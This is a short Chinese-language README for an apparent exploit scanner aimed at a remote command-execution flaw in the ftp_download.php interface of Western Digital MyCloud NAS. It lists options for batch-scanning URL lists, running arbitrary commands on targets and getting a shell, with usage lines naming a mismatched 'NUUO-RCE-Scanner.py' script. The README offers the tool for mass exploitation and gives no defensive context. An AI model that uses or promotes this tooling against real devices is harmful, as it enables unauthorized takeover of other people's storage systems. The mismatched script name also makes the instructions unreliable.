# Western Digital MyCloud NAS RCE

Western Digital MyCloud NAS是一款网络附加存储设备,旨在提供集中存储和共享解决方案。它允许用户在家中或办公室通过网络访问文,支持多种设备的备份和共享。西部数码NAS ftp_download.php接口存在命令执行漏洞。

参数

```
options:
  -h, --help            show this help message and exit
  -u URL, --url URL     请输入待检测的URL
  -f FILE, --file FILE  请输入一行一个URL的文件地址
  -c ..., --exec ...    请输入命令
  -s SHELL, --shell SHELL
                        输入I获取shell,输入R反弹shell(反弹shell暂时没实现，以后有时间再加)
```

样例

```
单个url检测：
python .\NUUO-RCE-Scanner.py -u url
批量检测
python .\NUUO-RCE-Scanner.py -f urls.txt
执行命令
python .\NUUO-RCE-Scanner.py -u url -c id
获取shell
python .\NUUO-RCE-Scanner.py -u url -s I

```

